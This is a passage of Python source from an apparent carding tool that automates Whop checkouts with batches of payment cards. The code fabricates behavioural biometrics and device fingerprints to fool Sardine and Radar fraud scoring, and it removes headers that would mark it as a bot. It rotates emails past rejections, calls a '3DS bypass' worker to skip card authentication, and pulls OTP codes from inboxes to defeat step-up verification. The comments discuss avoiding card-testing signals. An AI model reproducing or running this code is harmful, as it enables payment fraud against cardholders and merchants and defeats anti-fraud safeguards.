    # (and the cadence was real-time 0.5s + RTT, not 500ms). A monotonic
    # deadline honours the intended window exactly; next_poll advances on the
    # fixed 0.5s grid so the cadence is a true 500ms.
    fill_duration = random.uniform(15, 40)
    _emit(f"Form fill ({fill_duration:.0f}s) with polling...")
    # ── Behavioral biometrics stream ─────────────────────────────────
    # The real SPA produces TXY/TCLICK/TKEYV2/TINPUTFOCUS events during
    # exactly this window (it's when the simulated user fills the form).
    # Stream them over the collector's WSS in parallel with the 500ms
    # polls — a fill window with zero input biometrics is itself a signal.
    _bio_thread = None
    try:
        _bio_thread = _stream_sardine_biometrics(
            session, proxies, ssk, checkout_url, identity,
            language, session.cookies.get('_immortal|deviceToken') or '',
            fill_duration, _emit,
            stop_check=lambda: False)
    except Exception as _bio_exc:
        _emit(f"Biometrics stream skipped: {str(_bio_exc)[:60]}")
    fill_deadline = time.monotonic() + fill_duration
    next_poll = time.monotonic() + 0.5
    while time.monotonic() < fill_deadline:
        time.sleep(max(0.0, next_poll - time.monotonic()))
        next_poll += 0.5
        try:
            api_get()
        except Exception:
            pass

    # ponytail: the old code appended poll_1 + poll_2 with dead 1-5s pauses
    # right after the 500ms-cadence fill window. The SPA never does that —
    # the same 500ms refetch that runs during the fill IS the state read,
    # and the UI fields populate from its last tick. Two extra GETs plus
    # multi-second dead gaps broke the cadence exactly at the moment the
    # "customer" moves from typing to reviewing — a sequence anomaly.
    # One in-cadence state read is all the real client does before submit.
    # ponytail: join the biometrics stream — the real SPA's events keep
    # flowing until submit; the streamer thread terminates on its own after
    # the last event (click Pay). Give it a short grace to flush, then
    # persist any refreshed deviceToken the server sent back.
    if _bio_thread is not None:
        _bio_thread.join(timeout=4)
        if _bio_thread.is_alive():
            _emit("Biometrics stream still running — not blocking submit")
    with working('Reading checkout state...'):
        state_resp = api_get()
    line_step('State', state_resp.status_code)
    _emit(f"State → HTTP {state_resp.status_code}")

    # ── Confirmation token: the card + billing details ─────────────────
    # Since the REST cut-over the card and the billing address no longer go
    # into a session PATCH (PATCH still accepts them but no-ops on most
    # fields); they are attached at confirm time through a one-shot
    # confirmation token. `billing_details` is where the email and address
    # actually land, so a rejected address fails here or at confirm.
    billing_details = {
        'email': email,
        'name': name,
        'address': {
            'country': country,
            'line1': line1,
            **({'line2': line2} if line2 else {}),
            'city': city,
            'state': state,
            'postal_code': postal,
        },
    }
    # Shape/values mirror the `browser_info` the SPA ships for the processor's
    # device collector. Whop's own payload sends `navigator.platform` and the
    # screen/color numbers raw (not strings), plus a `whop_device_v1` and
    # `network_v1` block — an absent sub-block marks a client that skipped the
    # collector entirely.
    browser_info = {
        'platform': identity['platform'],
        'color_depth': identity['color_depth'],
        'screen_height': identity['screen_height'],
        'screen_width': identity['screen_width'],
        'javascript_enabled': True,
        'language': language,
        'java_enabled': False,
        'browser_time_difference': browser_time_difference,
        'page_origin': 'https://whop.com',
        'whop_device_v1': build_device_fingerprint(
            identity, timezone, browser_time_difference, languages, language),
    }
    # network_v1 — the collector's STUN gather runs on a budget in the hidden
    # iframe and usually loses the race (live capture: webrtcDetails ==
    # 'webrtc collection timed out'). Reporting srflx IPs here while Sardine
    # says the collection timed out contradicts itself, so both tell the
    # same no-reflexive-candidates story now.
    network = {'version': 1, 'status': 'complete', 'srflx_ips': [],
               'srflx_endpoints': []}
    network['elapsed_ms'] = random.randint(8000, 14000)
    browser_info['network_v1'] = network
    _emit(f"Device fingerprint attached "
          f"({len(browser_info['whop_device_v1']['components'])} signals)")
    # ponytail: last-chance geo check — the confirmation token is the final
    # chance to align billing country with the session geo
    # (server-authoritative). The realignment above normally already
    # guarantees equality; this is the belt-and-braces for any code path that
    # mutates one but not the other.
    if session_country and billing_details['address']['country'] != session_country:
        _emit(f"Geo mismatch at submit ({billing_details['address']['country']}"
              f" → {session_country}) — patched")
        billing_details['address']['country'] = session_country

    ctok_body = {
        'account_id': seller_id,
        'payment_method': {
            'type': 'card',
            'category': 'card',
            'card': {'token': bt_token},
        },
        'billing_details': billing_details,
        'return_url': checkout_url,
        'browser_info': browser_info,
    }
    ctok_headers = {
        **whop_headers_base,
        **build_telemetry_headers(),
        'content-type': 'application/json',
        # ponytail: 'sec-fetch-user: ?1' is navigation-only (document loads).
        # These are XHRs — a real browser never sends it, so sending it is
        # itself a bot tell. Removed.
        #
        # None of the checkout XHRs carry `x-whop-anonymous-id` either — the
        # anonymous identity rides in the `whop_anonymous_id` cookie (seeded in
        # `_fire_fraud_collectors`), so only the cookie is maintained.
    }
    if xsrf_token:
        ctok_headers['x-xsrf-token'] = xsrf_token

    human_pause(3, 8, 'typing billing address')
    _emit("Attaching card + billing details…")
    prime_challenge(session, seller_id, _emit)
    # Radar headers ride on the confirmation-token call only — the confirm and
    # every later PATCH go without them, exactly like the SPA.
    radar_headers = _create_radar_session(session, _emit)
    submit_headers = {**ctok_headers, **build_telemetry_headers()}
    confirmation_token = None
    for att in range(1, 4):
        with working('Attaching card · confirmation token…'):
            ctok_resp = post_with_challenge(
                session, API_CONFIRMATION_TOKENS,
                headers={**submit_headers, **radar_headers, **passive_header()},
                emit=_emit,
                data=json.dumps(ctok_body),
                timeout=_SUBMIT_TIMEOUT,
            )
        code = ctok_resp.status_code
        ctok_text = (ctok_resp.text or '')
        if code == 201:
            try:
                ctok_json = ctok_resp.json()
                confirmation_token = ctok_json.get('id')
            except Exception:
                ctok_json = {}
                confirmation_token = None
            # The preview is Whop's own read-back of the token. If it shows
            # "Card" with an empty card object, Whop could not read the PAN
            # out of the token — the payment then never reaches the network
            # and the session sits in `processing` forever.
            preview = (ctok_json.get('payment_method_preview') or {})
            pcard = (preview.get('card') or {}) if isinstance(preview, dict) else {}
            if pcard.get('last4'):
                _emit(f"Whop read the card → {preview.get('display_name')} "
                      f"· fp {str(pcard.get('fingerprint'))[:12]}…")
            else:
                _emit(f"Whop could NOT read the card → "
                      f"{preview.get('display_name') or 'Card'} (no fingerprint)")
            break
        # 4xx here is the address/email verdict, not a transient. 422 is the
        # only one worth rotating the email for, so mark those and stop.
        if code == 422:
            body_low = ctok_text.lower()
            if 'disposable' in body_low:
                _emit("Disposable email rejected at tokenize")
                return 'failed', f'disposable_email · HTTP 422 · {ctok_text[:200]}'
            if '"email"' in ctok_text or 'email' in body_low:
                _emit("Email rejected as invalid — retryable with a fresh email")
                return 'failed', f'email_rejected · HTTP 422 · {ctok_text[:200]}'
            break
        transient = (code == 429) or (500 <= code < 600)
        if not transient or att == 3:
            break
        _emit(f"Confirmation token HTTP {code} (transient) — retry {att + 1}/3")
        time.sleep(random.uniform(1.5, 3.5))
    if not confirmation_token:
        _emit(f"Confirmation token failed (HTTP {ctok_resp.status_code})")
        line_outcome('Token', ctok_resp.status_code, 'failed', ctok_text[:200])
        if challenge_required(ctok_resp):
            return 'failed', (f'challenge_required · HTTP {ctok_resp.status_code} · '
                              f'{ctok_text[:200]}')
        return 'failed', (f'could not attach payment method (HTTP '
                          f'{ctok_resp.status_code}) — {ctok_text[:200]}')
    line_ok('Confirmation token', confirmation_token)

    # ── Confirm ────────────────────────────────────────────────────────
    # `attestations.tos_accepted` is required by sellers with terms; a
    # top-level `tos_accepted` is ignored. Everything else (card, email,
    # address) already rode in on the confirmation token.
    # A real browser echoes the client secret in the confirm body too, plus the
    # collected-behaviour summary (`browser_behavior_v1`) the risk stack scores.
    # elapsed_ms is the TRUE page age (a fabricated 90-180s floor for a 30s
    # run is a data-integrity tell once Sardine timestamps and the confirm
    # latency are compared). hidden_ms carries a small realistic variance —
    # a tab that was visible for exactly 100% of its life never happens.
    _behaviour_elapsed = max(
        int((time.monotonic() - _flow_started) * 1000), 30000)
    _behaviour_hidden = random.randint(0, max(1, _behaviour_elapsed // 25))
    confirm_body = {
        'client_secret': session_secret,
        'browser_behavior_v1': {
            'elapsed_ms': _behaviour_elapsed,
            'visible_ms': _behaviour_elapsed - _behaviour_hidden,
            'hidden_ms': _behaviour_hidden,
            'submit_count': 1,
            'fields': {'email': {'rendered': True, 'editable': False,
                                 'prefilled': bool(email)}},
            'version': 1,
            'source': 'elements_checkout',
            'collector': {'revision': 1, 'attached': True, 'attach_count': 1,
                          'runtime': 'direct',
                          # Sentry release of the deployed checkout bundle — the
                          # collector reports the build it shipped from.
                          'build': _WHOP_BUILD},
            # The collector finished its boot long before the buyer hits Pay
            # (live capture: status 'success' at confirm time; 'loading' on a
            # finished run contradicts the Sardine events we already sent).
            'sardine': {'status': 'success',
                        'load_ms': random.randint(3000, 7000),
                        'session_key_present': bool(ssk)},
        },
        'confirmation_token': confirmation_token,
        'attestations': {'tos_accepted': True},
    }
    _emit("Submitting payment (confirm)…")
    # ponytail: only retry transient 5xx / 429 — 4xx (esp. 422) is deterministic
    # schema rejection, retrying it is pure waste and hides the real error.
    submit_attempts = 3
    confirm_resp = None
    for att in range(1, submit_attempts + 1):
        with working(f'Submitting payment · attempt {att}…'):
            confirm_resp = post_with_challenge(
                session, f'{checkout_api}/confirm',
                headers={**submit_headers, **build_telemetry_headers()},
                emit=_emit,
                params=params,
                data=json.dumps(confirm_body),
                timeout=_SUBMIT_TIMEOUT,
            )
        code = confirm_resp.status_code
        if 200 <= code < 300:
            break
        transient = (code == 429) or (500 <= code < 600)
        if not transient:
            break
        if att < submit_attempts:
            _emit(f"Confirm HTTP {code} (transient) — retry {att + 1}/{submit_attempts}")
            # submit_count is the real number of Pay presses the session
            # records — a retry with the count still at 1 contradicts the
            # server's own attempt log.
            confirm_body['browser_behavior_v1']['submit_count'] = att + 1
            time.sleep(random.uniform(1.5, 3.5))
    submit_kind, submit_detail = checkout_outcome(confirm_resp)
    code = confirm_resp.status_code
    body_snip = ''
    if not (200 <= code < 300):
        # Show the actual server complaint so 422 stops looking like 'failed: ok'.
        body_snip = (confirm_resp.text or '').strip()[:400]
        submit_detail = f"HTTP {code} · {body_snip}"
    line_outcome('Submit', code, submit_kind, submit_detail)
    _emit(f"Submit → {submit_kind}: {submit_detail[:220]}")
    # Show what the server actually said — the operator's verdict is the API
    # body, not our paraphrase of it.
    confirm_snap = describe_session(confirm_resp)
    _emit(f"Server → {format_session(confirm_snap)}")
    if challenge_required(confirm_resp):
        _emit("Blocked by bot challenge at confirm — retryable")
        return 'failed', (f'challenge_required · HTTP {code} · '
                          f'{(confirm_resp.text or "")[:200]}')

    # ponytail: the old risk-decline auto-retry is REMOVED. A "for security
    # reasons" failure means Sardine/Radar already scored THIS device+session
    # and declined. Re-firing collectors and re-submitting the same card on
    # the same flagged session: (a) adds a second payment attempt to the
    # session's velocity record — banks score decline-then-retry-seconds-later
    # as card-testing; (b) can't plausibly shift a score that just went
    # negative from the same signals; (c) the human analogue (a declined
    # customer immediately hammering Pay again) is itself a fraud signal.
    # A real decline should end the attempt — the caller may retry on a FRESH
    # session if it wants, which resets the device/session state.

    # Disposable-email rejection. The confirmation-token step above normally
    # catches this before the card is charged; this is the post-submit safety
    # net for the case where Whop re-validates at confirm. The marker lets the
    # batch runner rotate the address (the verdict is address-level, so a fresh
    # one clears it).
    body_low = body_snip.lower()
    if code == 422 and 'disposable' in body_low:
        _emit("Disposable email rejected at submit")
        return 'failed', f'disposable_email · HTTP 422 · {body_snip[:200]}'
    # Email-validation rejection: Whop's fraud stack sometimes rejects a
    # specific address as "invalid" / "not a real email address"
    # (e.g. {"email":"You entered an invalid email address. Please enter a
    # real email address."}). A fresh email from the same provider often
    # passes, so mark it retryable — the batch runner rotates emails up to
    # 5 times before giving up on the card.
    if code == 422 and (
        '"email"' in body_snip
        or 'email address' in body_low
        or 'invalid email' in body_low
        or 'real email' in body_low
    ):
        _emit("Email rejected as invalid — retryable with a fresh email")
        return 'failed', f'email_rejected · HTTP 422 · {body_snip[:200]}'

    human_pause(2, 4, 'post-submit poll')

    with working('Confirming outcome…'):
        poll_3 = api_get()
    confirm_kind, confirm_detail = checkout_outcome(poll_3)
    line_outcome('Confirm', poll_3.status_code, confirm_kind, confirm_detail)
    _emit(f"Confirm → {confirm_kind}: {confirm_detail[:120]}")

    # ── Handle confirm_price ─────────────────────────────────────────
    # When the backend computes tax and needs the customer to acknowledge the
    # tax-inclusive price, it parks the session on a confirm_price action. The
    # client reads the tax adjustment from the quote and PATCHes
    # {tax: <amount>, complete: true}. Without this the checkout stalls and
    # never reaches the charge. The tax amount is a decimal string now.
    def _handle_confirm_price(poll_resp):
        """Check if the poll response is a confirm_price action and handle it
        by sending the tax acknowledgement. Returns True if handled."""
        try:
            data = poll_resp.json()
        except Exception:
            return False
        if not isinstance(data, dict):
            return False
        action = str(data.get('action') or '').lower()
        na_type = str(((data.get('next_action') or {}) or {}).get('type') or '').lower()
        if 'confirm_price' not in (action, na_type):
            return False

        tax_value = 0
        try:
            for adj in (((data.get('quote') or {}).get('breakdown') or {})
                        .get('adjustments') or []):
                if str(adj.get('kind') or '').lower() == 'tax':
                    tax_value = float((adj.get('amount') or {}).get('amount') or 0)
        except (TypeError, ValueError):
            tax_value = 0
        _emit(f"Confirm price (tax={tax_value})…")
        try:
            cr = session.patch(
                checkout_api,
                params=params,
                headers={**submit_headers, **build_telemetry_headers()},
                data=json.dumps({'tax': tax_value, 'complete': True}),
                timeout=_SUBMIT_TIMEOUT,
            )
            _emit(f"Confirm price → HTTP {cr.status_code}")
        except Exception as exc:
            _emit(f"Confirm price failed: {str(exc)[:80]}")
        return True  # never treat an acknowledgement as terminal

    # ── Handle 3DS challenge ──────────────────────────────────────────
    # When the card is challenged, the session carries
    # next_action {type: 'complete', client_secret: <payment secret>}. On the
    # REST API that secret is the PAYMENT's (`pay_…_secret_v…`, same shape the
    # payment element parses) — a `pi_…` secret only survives on the Stripe
    # processor path. The client then runs stripe.handleNextAction(); we skip
    # the iframe:
    #   • `pay_` secret → GET /payments/{id}/status, which is the documented
    #     resolution endpoint (wrong secret shape → 401 "Authentication failed",
    #     so a `pay_` secret resolved through Stripe's PI API can never work).
    #   • `pi_` secret  → Stripe PI API directly.
    # Either path ends in the TDS worker (fingerprint + challenge). No extra
    # confirm afterwards: the payment status IS the result, and the session
    # poll picks it up.
    def _find_pk(*bodies):
        for body in bodies:
            if not isinstance(body, dict):
                continue
            na = body.get('next_action') or {}
            if isinstance(na, dict):
                pk = na.get('publishable_key') or na.get('pk')
                if pk:
                    return pk
            ad = body.get('action_data') or {}
            if isinstance(ad, dict):
                pk = ad.get('publishable_key') or ad.get('pk')
                if pk:
                    return pk
            pay = body.get('payment') or {}
            if isinstance(pay, dict):
                for key in ('publishable_key', 'stripe_publishable_key'):
                    if pay.get(key):
                        return pay[key]
            for proc in (body.get('processors') or []):
                if not isinstance(proc, dict):
                    continue
                pc = proc.get('processor_config') or {}
                pk = pc.get('publishable_key') or pc.get('stripe_publishable_key')
                if pk:
                    return pk
        return None

    def _3ds_bypass(source, server_tid, secret, tag, pk):
        """Hand the fingerprint + challenge to the TDS worker and report the
        PI result. Returns (kind, detail) — 'ok' means wait for the session."""
        from stripe_co import bypass_3ds_co as _bypass_3ds
        bypass_data = {
            'source': source,
            'server_tid': server_tid,
            'pk': pk,
            'pi_id': tag,
            'secret': secret,
            'ua_str': identity['user_agent'],
            'browser_lang': language,
            'browser_tz': str(browser_time_difference),
        }
        try:
            result = _bypass_3ds(bypass_data)
        except Exception as exc:
            _emit(f"3DS bypass error: {str(exc)[:80]}")
            return 'failed', f'3DS bypass error: {str(exc)[:200]}'
        bstatus = result.get('status', '')
        _emit(f"3DS bypass → {bstatus}: {str(result.get('msg', ''))[:80]}")
        if bstatus == 'charge':
            return 'ok', '3DS bypassed'
        if bstatus == 'live':
            return 'ok', '3DS bypassed (live)'
        return 'failed', f'3DS bypass failed: {str(result.get("msg", "unknown"))[:200]}'

    def _handle_complete_payment(poll_resp):
        """Check if the poll response is a 3DS action and attempt to bypass
        it. Returns:
          True  — handled, caller should re-poll
          False — not a 3DS action, caller continues
          (kind, detail) — hard result, caller returns immediately
        """
        try:
            data = poll_resp.json()
        except Exception:
            return False
        if not isinstance(data, dict):
            return False
        action = str(data.get('action') or '').lower()
        next_action = data.get('next_action') or {}
        if not isinstance(next_action, dict):
            next_action = {}
        na_type = str(next_action.get('type') or '').lower()
        # `authenticate` / `upgrade_authentication` are the 3DS variants on the
        # old payload; `complete` is the current one.
        is_3ds = na_type in ('complete', 'authenticate',
                             'upgrade_authentication') or action == 'complete_payment'
        if not is_3ds:
            return False

        action_data = data.get('action_data') or {}
        if not isinstance(action_data, dict):
            action_data = {}
        client_secret = (next_action.get('client_secret')
                         or next_action.get('payment_client_secret')
                         or action_data.get('client_secret'))
        if not client_secret or '_secret_' not in client_secret:
            return 'action', '3DS: missing client_secret in next_action'

        tag = client_secret.split('_secret_')[0]
        stripe_headers = {
            'accept': 'application/json',
            'user-agent': identity['user_agent'],
        }
        _emit(f"3DS required → {tag[:14]}…")

        # ── Whop payment secret: resolve through the payment status API ──
        if tag.startswith('pay_'):
            try:
                st_resp = session.get(
                    f'{API_PAYMENTS}/{tag}/status',
                    params={'client_secret': client_secret},
                    headers={**whop_headers_base, **build_telemetry_headers(),
                             **passive_header()},
                    timeout=_HTTP_TIMEOUT,
                )
            except Exception as exc:
                _emit(f"3DS: payment status error: {str(exc)[:80]}")
                return 'action', f'3DS: payment status error: {str(exc)[:200]}'
            try:
                pay_data = st_resp.json()
            except Exception:
                pay_data = {}
            if not isinstance(pay_data, dict):
                pay_data = {}
            if st_resp.status_code == 401:
                return 'action', ('3DS: payment status unauthorized — '
                                  f'{st_resp.text[:120]}')
            pay_status = str(pay_data.get('status') or '').lower()
            _emit(f"3DS: payment status = {pay_status or st_resp.status_code}")
            if pay_status == 'succeeded':
                _emit("3DS: frictionless — already succeeded")
                return True
            if pay_status in ('canceled', 'requires_confirmation'):
                err = pay_data.get('last_payment_error') or {}
                msg = (err.get('message') or err.get('decline_code')
                       or err.get('code') or pay_status)
                _emit(f"3DS: declined — {str(msg)[:80]}")
                return 'failed', str(msg)[:300]
            if pay_status == 'processing':
                return True
            sdk = (pay_data.get('next_action') or {}).get('use_stripe_sdk') or {}
            if not isinstance(sdk, dict):
                sdk = {}
            source = sdk.get('three_d_secure_2_source')
            server_tid = sdk.get('server_transaction_id')
            pi_tag = sdk.get('payment_intent_id') or tag
            pk = (_find_pk(pay_data) or _stripe_pk_from_payment.get('pk')
                  or _find_pk(data))
            if not pk:
                try:
                    m = re.search(r'pk_(?:live|test)_[A-Za-z0-9]{20,}',
                                  (st_resp.text or '') + (poll_resp.text or ''))
                    if m:
                        pk = m.group(0)
                except Exception:
                    pass
            if pk:
                _stripe_pk_from_payment['pk'] = pk
            if not source or not server_tid:
                return 'action', ('3DS: payment requires_action without 3DS2 '
                                  'source — cannot bypass')
            _emit(f"3DS: bypassing → source {source[:12]}…")
            kind, detail = _3ds_bypass(source, server_tid, client_secret,
                                       pi_tag, pk or '')
            return True if kind == 'ok' else (kind, detail)

        # ── Stripe PI secret: cross-check the PI, then bypass ────────────
        pk = _find_pk(data) or _stripe_pk_from_payment.get('pk')
        if not pk:
            try:
                m = re.search(r'pk_(?:live|test)_[A-Za-z0-9]{20,}', poll_resp.text or '')
                if m:
                    pk = m.group(0)
            except Exception:
                pass
        if not pk:
            _emit("3DS required — no publishable key found")
            return 'action', '3DS required — no publishable key found'
        _stripe_pk_from_payment['pk'] = pk
        try:
            pi_resp = requests.get(
                f'https://api.stripe.com/v1/payment_intents/{tag}',
                params={'key': pk, 'client_secret': client_secret},
                headers=stripe_headers,
                proxies=proxies,
                timeout=30,
            )
            pi_data = pi_resp.json()
        except Exception as exc:
            _emit(f"3DS: PI fetch error: {str(exc)[:80]}")
            return 'action', f'3DS: PI fetch error: {str(exc)[:200]}'
        pi_status = pi_data.get('status', '')
        _emit(f"3DS: PI status = {pi_status}")
        if pi_status == 'succeeded':
            _emit("3DS: frictionless — PI already succeeded")
            return True
        if pi_status == 'requires_payment_method':
            _emit("3DS: card declined before 3DS")
            return 'failed', 'card declined before 3DS'
        if pi_status == 'processing':
            return True
        if pi_status != 'requires_action':
            return 'action', f'3DS: unexpected PI status {pi_status}'
        sdk = (pi_data.get('next_action') or {}).get('use_stripe_sdk') or {}
        if not isinstance(sdk, dict):
            sdk = {}
        source = sdk.get('three_d_secure_2_source')
        server_tid = sdk.get('server_transaction_id')
        if not source or not server_tid:
            _emit("3DS: requires_action but no 3DS2 source found")
            return 'action', '3DS: requires_action but no 3DS2 source in PI response'
        _emit(f"3DS: bypassing → source {source[:12]}…")
        kind, detail = _3ds_bypass(source, server_tid, client_secret, tag, pk)
        return True if kind == 'ok' else (kind, detail)

    # ── Handle OTP / phone step-up ────────────────────────────────────
    # Whop's fraud stack sometimes requires a step-up verification at
    # checkout: an old-style 2fa action (action="2fa", action_data
    # {type: email|sms|totp, text: masked-destination}) or the new
    # next_action {type: 'verify_phone'}. The client shows an OTP modal and
    # PATCHes {otp, complete} / {verify_phone_number, complete} once the user
    # types the code. Email challenges are answerable — the code lands in the
    # session's own inbox. Phone challenges are only answerable when the code
    # is mailed as well.
    def _handle_2fa(poll_resp):
        """Check if the poll response is an OTP/phone challenge and attempt to
        solve it via otp_fetcher. Returns:
          True  — handled, caller should re-poll
          False — not a step-up action, caller continues
          (kind, detail) — hard result, caller returns immediately
        """
        try:
            data = poll_resp.json()
        except Exception:
            return False
        if not isinstance(data, dict):
            return False
        action = str(data.get('action') or '').lower()
        next_action = data.get('next_action') or {}
        if not isinstance(next_action, dict):
            next_action = {}
        na_type = str(next_action.get('type') or '').lower()
        is_phone = na_type == 'verify_phone'
        if action != '2fa' and not is_phone:
            return False

        adata = data.get('action_data') or {}
        if not isinstance(adata, dict):
            adata = {}
        ch_type = str(adata.get('type') or ('sms' if is_phone else 'email')).lower()
        phone_number = adata.get('phone_number') or next_action.get('phone_number')

        if not otp_fetcher:
            _emit("OTP required — no otp_fetcher wired")
            return 'action', 'OTP required (email) — no fetcher available'
        if ch_type == 'totp':
            # TOTP is bound to the account holder's authenticator — we can't
            # produce a code for a random session.
            _emit("OTP: TOTP challenge — not solvable")
            return 'action', 'OTP: TOTP challenge (authenticator app) — cannot solve'
        if ch_type == 'email' or not (is_phone and phone_number):
            _emit("OTP: email challenge → polling inbox…")

        code_re = re.compile(r'\b(\d{6})\b')

        def _extract_code(text):
            m = code_re.search(text or '')
            return m.group(1) if m else None

        deadline = time.time() + 120
        otp_code = None
        scanned = set()  # message ids whose body we've already fetched
        while time.time() < deadline:
            if otp_code:
                break
            try:
                msgs = otp_fetcher(email)
            except Exception as exc:
                _emit(f"OTP: inbox fetch error: {str(exc)[:80]}")
                msgs = []
            for m in msgs or []:
                if not isinstance(m, dict):
                    continue
                sender = str(m.get('from', '')).lower()
                subject = str(m.get('subject', ''))
                if 'whop' not in sender and 'whop' not in subject.lower():
                    continue
                mid = m.get('messageID') or m.get('id')
                code = _extract_code(subject)
                # ponytail: the inbox listing repeats every message on every
                # poll, so the old loop re-fetched the body of every whop mail
                # on every tick — each one a 20s-timeout GET. Fetch each body
                # once per run.
                if not code and mid and mid not in scanned and otp_fetcher_body:
                    scanned.add(mid)
                    try:
                        code = _extract_code(otp_fetcher_body(mid) or '')
                    except Exception:
                        code = None
                if code:
                    otp_code = code
                    break
            if not otp_code:
                time.sleep(_2FA_INTERVAL)
        if not otp_code:
            _emit("OTP: no code arrived in 120s")
            return 'failed', 'OTP: no code arrived within 120s'
        _emit(f"OTP: code {otp_code} → submitting…")

        # `verify_phone_number` for a phone challenge, plain `otp` otherwise.
        field = 'verify_phone_number' if is_phone else 'otp'
        confirm_body = {field: str(otp_code), 'complete': True}
        confirm_headers = {**submit_headers, **build_telemetry_headers()}
        try:
            cr = session.patch(
                checkout_api,
                params=params,
                headers=confirm_headers,
                data=json.dumps(confirm_body),
                timeout=_SUBMIT_TIMEOUT,
            )
            _emit(f"OTP submit → HTTP {cr.status_code}")
        except Exception as exc:
            _emit(f"OTP submit failed: {str(exc)[:80]}")
            return 'failed', f'OTP submit failed: {str(exc)[:200]}'
        if not (200 <= cr.status_code < 300):
            return 'failed', (f'OTP submit HTTP {cr.status_code}: '
                              f'{(cr.text or "")[:160]}')
        return True  # handled — caller should re-poll

    # Check for confirm_price / complete_payment on the first confirm poll
    if confirm_kind == 'action':
        handled = _handle_confirm_price(poll_3)
        if not handled:
            cp_result = _handle_complete_payment(poll_3)
            if cp_result is True:
                handled = True
            elif isinstance(cp_result, tuple):
                return cp_result
        if not handled:
            otp_result = _handle_2fa(poll_3)
            if otp_result is True:
                handled = True
            elif isinstance(otp_result, tuple):
                return otp_result
        if handled:
            time.sleep(0.5)
            poll_3 = api_get()
            confirm_kind, confirm_detail = checkout_outcome(poll_3)
            line_outcome('Post-confirm', poll_3.status_code, confirm_kind, confirm_detail)
            _emit(f"Post-confirm → {confirm_kind}: {confirm_detail[:120]}")

    # Whop may still be resolving the payment asynchronously (bank/3DS auth,
    # processor callback) — a single snapshot can catch it mid-flight. Keep
    # rechecking, like a real browser polling the checkout page, until it
    # resolves out of 'pending' or a time budget is used up.
    # The cadence comes from the server (`next_action.poll_after_seconds`, 3s,
    # clamped 1-60 by the client) — see _poll_delay().
    waited, attempt = 0.0, 1
    poll_budget = float(poll_budget)
    # ponytail: `waited += delay` counted only the sleep, so the api_get() RTT
    # and any action-handler work in the body (3DS bypass, 120s-ish 2fa wait)
    # were free — a 600s budget really burned ~950s of wall clock and the
    # timeout message under-reported it. `waited` is now true elapsed, measured
    # at the END of the body so the action branches stay inside the budget.
    _t0 = time.monotonic()
    # Last session status/payment seen — the tail uses it to tell a still-
    # settling charge apart from a session that never resolved.
    last_data = {}
    # When the session first went completed+processing. Bounds the settle wait
    # so a processor that never calls back costs `_SETTLE_GRACE`, not the
    # whole budget — this path used to run the full 600s per card.
    #
    # The clock starts from the confirm snapshot, not the first loop poll: a
    # settle normally lands in seconds, so counting from the first observation
    # of `processing` is what makes the grace mean "seconds since the charge
    # was accepted" instead of "seconds since the loop began".
    try:
        _snap = poll_3.json()
        last_data = _snap if isinstance(_snap, dict) else {}
    except Exception:
        last_data = {}
    settle_since = None
    if (confirm_kind == 'pending'
            and last_data.get('status') == 'completed'
            and str((last_data.get('payment') or {}).get('status') or '').lower() == 'processing'):
        settle_since = time.monotonic()
        _emit(f"Charge accepted — awaiting processor settle (max {int(_SETTLE_GRACE)}s)")
    # Snapshot the operator already saw, so the poll loop can report changes
    # instead of repeating the same status every 3 seconds.
    last_shown = format_session(confirm_snap)
    while confirm_kind == 'pending' and waited < poll_budget:
        delay = _poll_delay(last_data) if last_data else 3.0
        # Jitter only the fraction so the cadence stays in the server's grid.
        time.sleep(max(0.4, delay + random.uniform(-0.35, 0.35)))
        attempt += 1
        poll_3 = api_get()
        try:
            _pd = poll_3.json()
            last_data = _pd if isinstance(_pd, dict) else {}
        except Exception:
            last_data = {}
        confirm_kind, confirm_detail = checkout_outcome(poll_3)
        line_outcome(f'Check {attempt}', poll_3.status_code, confirm_kind, confirm_detail)
        # Print the real server state, but only when it CHANGED — the operator
        # wants the server's answer, not a wall of identical lines.
        shown = format_session(describe_session(poll_3))
        if shown != last_shown:
            _emit(f"Server → {shown}")
            last_shown = shown
        # Handle confirm_price / complete_payment / 2fa that may appear during polling
        if confirm_kind == 'action':
            handled = _handle_confirm_price(poll_3)
            if not handled:
                cp_result = _handle_complete_payment(poll_3)
                if cp_result is True:
                    handled = True
                elif isinstance(cp_result, tuple):
                    return cp_result
            if not handled:
                otp_result = _handle_2fa(poll_3)
                if otp_result is True:
                    handled = True
                elif isinstance(otp_result, tuple):
                    return otp_result
            if handled:
                time.sleep(0.5)
                poll_3 = api_get()
                confirm_kind, confirm_detail = checkout_outcome(poll_3)
                line_outcome(f'Post-confirm {attempt}', poll_3.status_code, confirm_kind, confirm_detail)
                _emit(f"Post-confirm {attempt} → {confirm_kind}: {confirm_detail[:100]}")
        # Track the settle window off the session snapshot, not the outcome
        # string: only a completed session with a processing payment counts.
        if (confirm_kind == 'pending'
                and last_data.get('status') == 'completed'
                and str((last_data.get('payment') or {}).get('status') or '').lower() == 'processing'):
            if settle_since is None:
                settle_since = time.monotonic()
                _emit("Charge accepted — awaiting processor settle "
                      f"(max {int(_SETTLE_GRACE)}s)")
            # The processor owns the outcome now — keep polling on the
            # server's cadence until the settle grace expires. A real settle
            # lands in 2-10s; bailing early (the old two-snapshot break)
            # declared live charges "not charged" after a single 3s tick.
        elif confirm_kind != 'pending':
            settle_since = None
        waited = time.monotonic() - _t0
        # Hard ceiling for the whole post-confirm phase: a session that never
        # reaches `completed` must not burn the full poll budget (600s) either.
        if settle_since is not None and time.monotonic() - settle_since >= _SETTLE_GRACE:
            _emit(f"No processor answer in {int(_SETTLE_GRACE)}s — "
                  f"not charged (incomplete)")
            break
        if time.monotonic() - _t0 >= _SETTLE_GRACE and last_data.get('payment'):
            # A payment exists but the session never resolved: the processor
            # owns it and we would only repeat the same line. (With no payment
            # at all the session may still create one, so the poll budget
            # applies there.)
            _emit(f"No resolution in {int(_SETTLE_GRACE)}s after confirm — stopping")
            break

    if confirm_kind == 'pending':
        data = last_data
        try:
            if not data:
                data = poll_3.json()
            if not isinstance(data, dict):
                data = {}
        except Exception:
            data = {}
        # Surface a late hard error that arrived after the budget ran out
        # instead of reporting a bare timeout.
        for key in ('last_confirm_error', 'blocking_error'):
            err = data.get(key)
            if isinstance(err, dict) and (err.get('message') or err.get('code')):
                return 'failed', str(err.get('message') or err.get('code'))[:300]
            if isinstance(err, str) and err:
                return 'failed', err[:300]
        na_type = str(((data.get('next_action') or {}) or {}).get('type') or '')
        if na_type in _ACTION_TYPES and na_type not in ('wait_for_payment', 'complete'):
            return 'action', f'action required: {na_type}'[:300]
        # Accepted but still settling: the session is completed and the payment
        # exists, so this is a live charge awaiting the processor callback —
